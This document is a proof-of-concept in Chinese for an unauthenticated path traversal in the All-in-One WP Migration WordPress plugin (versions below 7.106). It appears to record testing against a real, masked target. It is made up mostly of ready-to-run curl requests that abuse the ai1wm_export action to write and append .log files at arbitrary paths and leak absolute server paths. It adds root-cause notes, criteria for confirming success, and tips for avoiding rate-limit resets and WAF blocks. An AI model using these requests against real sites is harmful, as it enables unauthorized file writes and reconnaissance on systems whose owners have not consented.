# All-in-One WP Migration < 7.106 未认证路径穿越 → 任意位置 .log 写入
# 实测靶标：<TARGET>（WordPress + AI1WM 7.90 + LiteSpeed，源站 IP 直连）
# 全程 curl -4 -sk --noproxy '*'，单线程，发完立刻回读（连发会触发源站 TLS RST / code=000）

T=https://<TARGET>

# ---- 0) 版本判定（决定性前置）----
curl -sk --noproxy '*' "$T/wp-content/plugins/all-in-one-wp-migration/readme.txt" | grep -i 'Stable tag'
# 期望：Stable tag: 7.90   → 属 <7.106 影响区间

# ---- 1) 阴性基线：未注册 action 的统一拒绝形态 ----
curl -sk --noproxy '*' -o /dev/null -w '%{http_code} %{size_download}\n' \
  -X POST "$T/wp-admin/admin-ajax.php" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data 'action=zz_nonexistent_45317'
# 期望：400 / 1B（body 为 0）。若回 200/0B 说明该 action 名可能被占用，换名重做基线

# ---- 2) nopriv 处理器可达性（secret_key 无效也会走到 exit）----
curl -sk --noproxy '*' -o /dev/null -w '%{http_code} %{size_download}\n' \
  -X POST "$T/wp-admin/admin-ajax.php" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data 'action=ai1wm_export&secret_key=invalidkey45317&storage=/../../../../uploads/probe0'
# 期望：200 / 0B（无任何错误回显）

# ---- 3) 穿越写入 #1：4 级 → wp-content/uploads/ ----
curl -sk --noproxy '*' -o /dev/null -w '%{http_code} %{size_download}\n' \
  -X POST "$T/wp-admin/admin-ajax.php" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data 'action=ai1wm_export&secret_key=x&storage=/../../../../uploads/probe1'
curl -sk --noproxy '*' -D - "$T/wp-content/uploads/probe1.log"
# 期望：GET 200 / ~265B / Content-Type: text/plain
# 正文形如：
#   Nov 09 2026 21:46:10
#   {"type":8192,"message":"... deprecated","file":"/home/<user>/domains/<domain>/public_html/wp-content/plugins/...","line":33}
# 该 JSON 直接泄出 Web 绝对路径与插件栈

# ---- 4) 追加语义（fopen(...,'a')，不是仅首次创建）----
# 用同一个 storage 值再发一次第 3 步，再回读：期望同一 URL 变为 200 / ~530B / 6 行（两份带时间戳记录）

# ---- 5) 穿越写入 #2：5 级 → 站点根（public_html/）----
curl -sk --noproxy '*' -o /dev/null -w '%{http_code} %{size_download}\n' \
  -X POST "$T/wp-admin/admin-ajax.php" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data 'action=ai1wm_export&secret_key=x&storage=/../../../../../rootprobe45317'
curl -sk --noproxy '*' -o /dev/null -w '%{http_code} %{size_download}\n' "$T/rootprobe45317.log"
# 期望：POST 200/0B；GET 200 / ~265B

# ---- 6) 后缀与可执行性判定（证明只是文件写、不是 RCE）----
curl -sk --noproxy '*' -o /dev/null -w '%{http_code} %{size_download}\n' \
  -X POST "$T/wp-admin/admin-ajax.php" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data 'action=ai1wm_export&secret_key=x&storage=/../../../../uploads/nul45317.php%00'
curl -sk --noproxy '*' -o /dev/null -w 'php.log=%{http_code} %{size_download}\n' "$T/wp-content/uploads/nul45317.php.log"
curl -sk --noproxy '*' -o /dev/null -w 'php    =%{http_code} %{size_download}\n' "$T/wp-content/uploads/nul45317.php"
# 期望：POST 200/0B；.php.log = 200/265B；.php = 404
# ⇒ NUL 被 stripslashes_deep/PHP 剥离，后缀恒为 .log，响应 text/plain 不被 PHP 解析


# ================= 原理 / 前置条件 =================
# 1) class-ai1wm-main-controller.php 同时注册 wp_ajax_nopriv_ai1wm_export / wp_ajax_nopriv_ai1wm_import。
# 2) class-ai1wm-export-controller.php 执行序：
#      ① $params = array_merge($_GET, $_POST)
#      ② $ai1wm_params = $params              ← storage 在此被带走
#      ③ ai1wm_setup_errors()                 ← 注册 set_error_handler + register_shutdown_function
#      ④ ai1wm_verify_secret_key()            ← 到这里才校验，失败 exit
#    错误处理器已先行注册，所以第 ④ 步 exit 前的告警/停机仍会走写日志路径。
# 3) 受影响版本 ai1wm_error_path()：
#      return AI1WM_STORAGE_PATH . DIRECTORY_SEPARATOR . sprintf(AI1WM_ERROR_NAME, $nonce);
#    AI1WM_ERROR_NAME = 'error-log-%s.log'，$nonce 来自请求 storage 参数，未做 basename/过滤。
#    v7.106 修复：先 str_replace(chr(0),'',$nonce) 再套 ai1wm_basename()。
#    ⇒ AI1WM_STORAGE_PATH = wp-content/plugins/all-in-one-wp-migration/storage
#       拼接后 .../storage//../../../../uploads/x.log：4 级回到 wp-content，5 级到 public_html

# ================= 判据 =================
# 成立三件套（必须同时满足）：
#   a. readme 的 Stable tag < 7.106（或 7.106 修复特征不存在）
#   b. 未认证 POST 回 200/0B，且回读 URL 回 200 且正文是该站的 PHP 错误 JSON
#   c. 文件名带 .log 且响应 Content-Type: text/plain（不可执行）
# 阴性对照：同 URL 换未注册 action 应回 400/1B；若两者同形，说明 admin-ajax 被前置层统一改写，结论不成立。

# ================= 失败常见原因 =================
# · readme 显示 7.106 或更高 → 已修复，直接放弃
# · 回读 404 → storage 级数不对（该站 AI1WM_STORAGE_PATH 不是默认目录，或用了自定义 WP_CONTENT_DIR）
# · POST 200/0B 但回读 404 且账号目录不可写 → 错误处理器没被触发（站点无 PHP warning，日志文件未生成）
#   解决：补超过 max_input_vars 的参数制造 E_WARNING（这是公开 PoC 的同款做法）
# · 一次性大量请求 → 源站 RST / curl code=000；降为单线程、每发之间留间隔
# · .htaccess 或 WAF 拦 .log 回读 → 换落到 uploads 之外的可读目录，或用同目录已知静态文件对照

# ================= 影响边界（不要夸大） =================
# 只有「未认证任意位置 .log 创建/追加」+ 绝对路径泄露。
# 日志正文是 PHP 错误 JSON（攻击者不可控），后缀固定 .log、不被 PHP 解析 ⇒ 不构成 RCE，
# 也不构成伪造卡号/篡改订单的能力。